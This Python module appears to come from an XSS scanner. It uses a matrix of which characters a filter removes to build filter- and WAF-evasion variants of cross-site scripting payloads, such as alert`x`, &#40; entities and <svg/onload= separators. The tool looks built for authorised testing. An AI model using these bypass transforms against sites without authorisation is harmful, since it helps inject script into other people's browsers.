"""Matrix-driven filter/WAF evasion.

Generic scanners mutate payloads blindly. CrossInjector already knows, from the
character-survival matrix, *exactly which characters a filter removed or encoded*
- so it can mutate with intent: swap only the blocked characters for an
equivalent the filter let through, and leave a trail of why. These are
transformations of an already-context-correct payload, each gated on the matrix,
so they are tried only when they can actually help.

Transforms:
  * parens -> backtick tagged-template call   (alert(x) -> alert`x`)  when ( ) are
    filtered but ` survives - still a function call, no parentheses.
  * parens -> HTML entities (&#40; &#41;)      in HTML/attribute contexts, where the
    parser decodes them before JS runs, so a filter on literal ( ) is bypassed.
  * space -> slash separator (<svg/onload=)    when / survives - dodges filters
    keyed on spaces or on the literal "svg onload" string.
"""
from __future__ import annotations

from .contexts import Context
from .findings import CharMatrix

# contexts whose output is parsed as HTML (so &#40; style entities get decoded)
_HTML_LIKE = {
    Context.HTML_TEXT, Context.HTML_COMMENT, Context.TAG_NAME, Context.ATTR_NAME,
    Context.ATTR_DOUBLE, Context.ATTR_SINGLE, Context.ATTR_UNQUOTED, Context.UNKNOWN,
}


def expand(payloads: list[str], context: Context,
           matrix: CharMatrix | None, mark: str) -> list[str]:
    """Return `payloads` followed by matrix-justified evasion variants (deduped,
    order preserved, base candidates first)."""
    out: list[str] = []
    seen: set[str] = set()

    def add(p: str) -> None:
        if p and p not in seen:
            seen.add(p)
            out.append(p)

    for p in payloads:
        add(p)

    if matrix is None:
        return out

    parens_blocked = not matrix.survived("(", ")")
    backtick_ok = matrix.survived("`")
    alert_call = f"alert({mark})"
    for p in list(payloads):
        if "(" in p and ")" in p and parens_blocked and backtick_ok:
            add(p.replace("(", "`").replace(")", "`"))
        # alternate dialog sinks: when parens are stripped (a filter is clearly
        # active) also swap the sink, to beat filters that target the word "alert"
        # too. confirm`x`/prompt`x` still pop a dialog the verifier observes.
        if alert_call in p and parens_blocked and backtick_ok:
            add(p.replace(alert_call, f"confirm`{mark}`"))
            add(p.replace(alert_call, f"prompt`{mark}`"))
        if " " in p and matrix.survived("/"):
            add(p.replace(" ", "/"))
        if "(" in p and ")" in p and parens_blocked and context in _HTML_LIKE:
            add(p.replace("(", "&#40;").replace(")", "&#41;"))
    return out
